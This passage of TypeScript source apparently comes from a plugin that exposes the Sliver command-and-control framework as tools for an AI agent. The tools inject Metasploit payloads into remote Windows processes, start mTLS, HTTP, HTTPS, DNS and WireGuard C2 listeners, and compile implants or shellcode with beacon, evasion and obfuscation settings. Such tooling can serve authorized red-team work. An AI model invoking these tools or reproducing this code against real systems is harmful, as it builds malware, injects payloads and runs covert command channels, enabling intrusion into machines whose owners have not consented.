    name: "sliver_msf_remote",
    label: "Sliver: msf-remote",
    description:
      "Inject a Metasploit payload into a remote process by PID on the implant (Windows). Like sliver_msf but targets a specific process for stealth/stability.",
    parameters: Type.Object({
      ...TargetSchema,
      pid: Type.Number({ description: "Remote process PID to inject into" }),
      payload: Type.String({ description: "MSF payload string" }),
      lhost: Type.String({ description: "Handler host" }),
      lport: Type.Number({ description: "Handler port" }),
      encoder: Type.Optional(Type.String({ default: "" })),
      iterations: Type.Optional(Type.Number({ default: 0 })),
    }),
    async execute(_id, p) {
      try {
        const t = await getTarget(p);
        return jsonResult(
          await t.msfRemote(p.pid, p.payload, p.lhost, p.lport, p.encoder ?? "", p.iterations ?? 0),
        );
      } catch (e) {
        return errorResult(e);
      }
    },
  });


  // ---- Jobs & listeners ---------------------------------------------------

  pi.registerTool({
    name: "sliver_jobs",
    label: "Sliver: list jobs",
    description: "List active server-side jobs (listeners, etc).",
    parameters: Type.Object({}),
    async execute() {
      try {
        const c = await getClient();
        return jsonResult((await c.jobs()) ?? []);
      } catch (e) {
        return errorResult(e);
      }
    },
  });

  pi.registerTool({
    name: "sliver_job_kill",
    label: "Sliver: kill job",
    description: "Stop a job by numeric ID (e.g. tear down a listener).",
    parameters: Type.Object({ job_id: Type.Number() }),
    async execute(_id, p) {
      try {
        const c = await getClient();
        return jsonResult(await c.killJob(p.job_id));
      } catch (e) {
        return errorResult(e);
      }
    },
  });

  pi.registerTool({
    name: "sliver_listener_mtls",
    label: "Sliver: start mTLS listener",
    description: "Start an mTLS C2 listener on the server.",
    parameters: Type.Object({
      host: Type.String({ description: "Bind address (e.g. 0.0.0.0)" }),
      port: Type.Number({ minimum: 1, maximum: 65535 }),
    }),
    async execute(_id, p) {
      try {
        const c = await getClient();
        return jsonResult(await c.startMTLSListener(p.host, p.port));
      } catch (e) {
        return errorResult(e);
      }
    },
  });

  pi.registerTool({
    name: "sliver_listener_http",
    label: "Sliver: start HTTP listener",
    description: "Start an HTTP C2 listener.",
    parameters: Type.Object({
      domain: Type.String({ description: "Domain advertised to implants (can be empty)" }),
      host: Type.String({ description: "Bind address" }),
      port: Type.Number({ minimum: 1, maximum: 65535 }),
      website: Type.Optional(Type.String()),
      enforce_otp: Type.Optional(Type.Boolean({ default: false })),
    }),
    async execute(_id, p) {
      try {
        const c = await getClient();
        return jsonResult(await c.startHTTPListener(p.domain, p.host, p.port, p.website, p.enforce_otp));
      } catch (e) {
        return errorResult(e);
      }
    },
  });

  pi.registerTool({
    name: "sliver_listener_https",
    label: "Sliver: start HTTPS listener",
    description: "Start an HTTPS C2 listener (optionally via ACME).",
    parameters: Type.Object({
      domain: Type.String(),
      host: Type.String(),
      port: Type.Number({ minimum: 1, maximum: 65535 }),
      website: Type.Optional(Type.String()),
      acme: Type.Optional(Type.Boolean({ default: false })),
      enforce_otp: Type.Optional(Type.Boolean({ default: false })),
    }),
    async execute(_id, p) {
      try {
        const c = await getClient();
        return jsonResult(
          await c.startHTTPSListener(
            p.domain,
            p.host,
            p.port,
            p.website,
            p.acme,
            undefined,
            undefined,
            p.enforce_otp,
          ),
        );
      } catch (e) {
        return errorResult(e);
      }
    },
  });

  pi.registerTool({
    name: "sliver_listener_dns",
    label: "Sliver: start DNS listener",
    description: "Start a DNS C2 listener.",
    parameters: Type.Object({
      domains: Type.Array(Type.String(), { minItems: 1 }),
      canaries: Type.Optional(Type.Boolean({ default: true })),
      host: Type.String(),
      port: Type.Number({ minimum: 1, maximum: 65535, default: 53 }),
      enforce_otp: Type.Optional(Type.Boolean({ default: false })),
    }),
    async execute(_id, p) {
      try {
        const c = await getClient();
        return jsonResult(
          await c.startDNSListener(p.domains, p.canaries ?? true, p.host, p.port, p.enforce_otp),
        );
      } catch (e) {
        return errorResult(e);
      }
    },
  });

  pi.registerTool({
    name: "sliver_listener_wg",
    label: "Sliver: start WireGuard listener",
    description: "Start a WireGuard C2 listener.",
    parameters: Type.Object({
      host: Type.String({ description: "Bind address" }),
      port: Type.Number({ minimum: 1, maximum: 65535 }),
      tun_ip: Type.String({ description: "WireGuard tunnel IP for the implant peer" }),
      n_port: Type.Number({ description: "Implant n-port" }),
      key_port: Type.Number({ description: "Key exchange port" }),
    }),
    async execute(_id, p) {
      try {
        const c = await getClient();
        return jsonResult(await c.startWGListener(p.host, p.port, p.tun_ip, p.n_port, p.key_port));
      } catch (e) {
        return errorResult(e);
      }
    },
  });

  // ---- Implant builds -----------------------------------------------------

  pi.registerTool({
    name: "sliver_implants",
    label: "Sliver: list implant builds",
    description: "List previously built implant binaries on the server.",
    parameters: Type.Object({}),
    async execute() {
      try {
        const c = await getClient();
        return jsonResult(await c.implantBuilds());
      } catch (e) {
        return errorResult(e);
      }
    },
  });

  pi.registerTool({
    name: "sliver_implant_regenerate",
    label: "Sliver: regenerate implant",
    description:
      "Re-fetch a previously built implant binary by name. Saves it to the pi-sliver download dir and returns the path.",
    parameters: Type.Object({ name: Type.String() }),
    async execute(_id, p) {
      try {
        const c = await getClient();
        const file: any = await c.regenerate(p.name);
        const buf = toBuffer(file?.Data);
        const name = file?.Name ?? p.name;
        const path = saveDownload(name, buf);
        return jsonResult({ local_path: path, bytes: buf.length, name });
      } catch (e) {
        return errorResult(e);
      }
    },
  });

  pi.registerTool({
    name: "sliver_implant_delete",
    label: "Sliver: delete implant build",
    description: "Remove a built implant binary from the server's build cache.",
    parameters: Type.Object({ name: Type.String() }),
    async execute(_id, p) {
      try {
        const c = await getClient();
        await c.deleteImplantBuild(p.name);
        return textResult(`deleted ${p.name}`, { name: p.name });
      } catch (e) {
        return errorResult(e);
      }
    },
  });

  pi.registerTool({
    name: "sliver_implant_generate",
    label: "Sliver: generate implant",
    description:
      "Compile a new Sliver implant. Saves the binary to the pi-sliver download dir and returns the local path. Requires an external builder registered with the server (sliver-server builder).",
    parameters: Type.Object({
      name: Type.String({ description: "Implant name (also used as binary filename)" }),
      os: Type.Union(
        [Type.Literal("linux"), Type.Literal("darwin"), Type.Literal("windows")],
        { description: "Target operating system" },
      ),
      arch: Type.Optional(
        Type.Union([Type.Literal("amd64"), Type.Literal("386"), Type.Literal("arm64")], {
          description: "Target architecture",
          default: "amd64",
        }),
      ),
      format: Type.Optional(
        Type.Union(
          [
            Type.Literal("EXECUTABLE"),
            Type.Literal("SHARED_LIB"),
            Type.Literal("SERVICE"),
            Type.Literal("SHELLCODE"),
          ],
          { description: "Output format", default: "EXECUTABLE" },
        ),
      ),
      c2_url: Type.String({
        description:
          "C2 URL the implant dials back to. Scheme picks the transport: mtls://host:port, http(s)://host[:port], dns://domain, wg://…, tcppivot://…, namedpipe://…",
      }),
      is_beacon: Type.Optional(
        Type.Boolean({ description: "If true, build a beacon (checkin-based)", default: false }),
      ),
      beacon_interval_seconds: Type.Optional(Type.Number({ default: 60 })),
      beacon_jitter_seconds: Type.Optional(Type.Number({ default: 30 })),
      debug: Type.Optional(Type.Boolean({ default: false })),
      evasion: Type.Optional(Type.Boolean({ default: false })),
      obfuscate_symbols: Type.Optional(Type.Boolean({ default: true })),
      http_c2_config_name: Type.Optional(
        Type.String({ description: "Named HTTP C2 profile to embed (default: 'default')", default: "default" }),
      ),
    }),
    async execute(_id, p) {
      try {
        const c = await getClient();
        const formatMap: Record<string, number> = {
          SHARED_LIB: 0,
          SHELLCODE: 1,
          EXECUTABLE: 2,
          SERVICE: 3,
        };
        const includes = includeFlagsFor(p.c2_url);
        // ts-proto ImplantConfig — plain TS object; durations are decimal-string
        // nanoseconds; Include* flags must match the C2 transport.
        const config: any = {
          ID: "",
          ImplantBuilds: [],
          ImplantProfileID: "",
          IsBeacon: p.is_beacon ?? false,
          BeaconInterval: nsString(p.beacon_interval_seconds ?? 60),
          BeaconJitter: nsString(p.beacon_jitter_seconds ?? 30),
          GOOS: p.os,
          GOARCH: p.arch ?? "amd64",
          Debug: p.debug ?? false,
          Evasion: p.evasion ?? false,
          ObfuscateSymbols: p.obfuscate_symbols ?? true,
          TemplateName: "sliver",
          SGNEnabled: false,
          GoPackage: "",
          IncludeMTLS: includes.IncludeMTLS,
          IncludeHTTP: includes.IncludeHTTP,
          IncludeWG: includes.IncludeWG,
          IncludeDNS: includes.IncludeDNS,
          IncludeNamePipe: includes.IncludeNamePipe,
          IncludeTCP: includes.IncludeTCP,
          WGPeerTunIP: "",
          WGKeyExchangePort: 0,
          WGTcpCommsPort: 0,
          ReconnectInterval: nsString(60),
          MaxConnectionErrors: 1000,
          PollTimeout: nsString(360),
          C2: [{ ID: "", Priority: 0, URL: p.c2_url, Options: "" }],
          CanaryDomains: [],
          ConnectionStrategy: "",
          LimitDomainJoined: false,
          LimitDatetime: "",
          LimitHostname: "",
          LimitUsername: "",
          LimitFileExists: "",
          LimitLocale: "",
          Format: formatMap[p.format ?? "EXECUTABLE"],
          IsSharedLib: (p.format ?? "EXECUTABLE") === "SHARED_LIB",
          IsService: (p.format ?? "EXECUTABLE") === "SERVICE",
          IsShellcode: (p.format ?? "EXECUTABLE") === "SHELLCODE",
          RunAtLoad: false,
          DebugFile: "",
          exports: [],
          ShellcodeEncoder: 0,
          HTTPC2ConfigName: p.http_c2_config_name ?? "default",
          NetGoEnabled: false,
          TrafficEncodersEnabled: false,
          TrafficEncoders: [],
          Extension: "",
          Assets: [],
          Name: p.name,
        };
        const file: any = await c.generate(config, 600);
        const buf = toBuffer(file?.Data);
        const name = file?.Name ?? p.name;
        const local = saveDownload(name, buf);
        return jsonResult({ local_path: local, bytes: buf.length, name });
      } catch (e) {
        return errorResult(e);
      }
    },
  });

  // ---- /sliver command ----------------------------------------------------

  pi.registerCommand("sliver", {
    description: "pi-sliver controls — usage: /sliver [status|config|reconnect|disconnect]",
    handler: async (args, ctx) => {
      const cmd = args.trim().toLowerCase();
      const ui = ctx.ui;
      if (cmd === "" || cmd === "status") {
        const connected = !!client?.isConnected;
        const lines = [
          `pi-sliver: ${connected ? "connected" : "disconnected"}`,
          configPath
            ? `config: ${configPath}`
            : "config: <none — set PI_SLIVER_CONFIG or place a .cfg under ~/.sliver-client/configs/>",
          clientConfig
            ? `server: ${clientConfig.operator}@${clientConfig.lhost}:${clientConfig.lport}`
            : "server: -",
          lastError ? `last error: ${lastError}` : "",
          `download dir: ${DOWNLOAD_DIR}`,
        ].filter(Boolean);
        ui.notify(lines.join("\n"), connected ? "info" : "warning");
        return;
      }
      if (cmd === "config") {
        ui.notify(configPath ?? "no config selected", "info");
        return;
      }
      if (cmd === "reconnect") {
        try {
          eventSub?.unsubscribe();
        } catch {}
        eventSub = undefined;
        try {
          await client?.disconnect();
        } catch {}
        client = undefined;
        configPath = discoverConfigPath();
        try {
          await getClient();
          ui.notify("pi-sliver: reconnected", "info");
        } catch (e: any) {
          ui.notify(`pi-sliver: reconnect failed — ${e?.message ?? e}`, "error");
        }
        return;
      }
      if (cmd === "disconnect") {
        try {
          eventSub?.unsubscribe();
        } catch {}
        eventSub = undefined;
        try {
          await client?.disconnect();
        } catch {}
        client = undefined;
        ui.notify("pi-sliver: disconnected", "info");
        return;
      }
      ui.notify(
        "pi-sliver: usage — /sliver [status|config|reconnect|disconnect]",
        "info",
      );
    },
  });
}
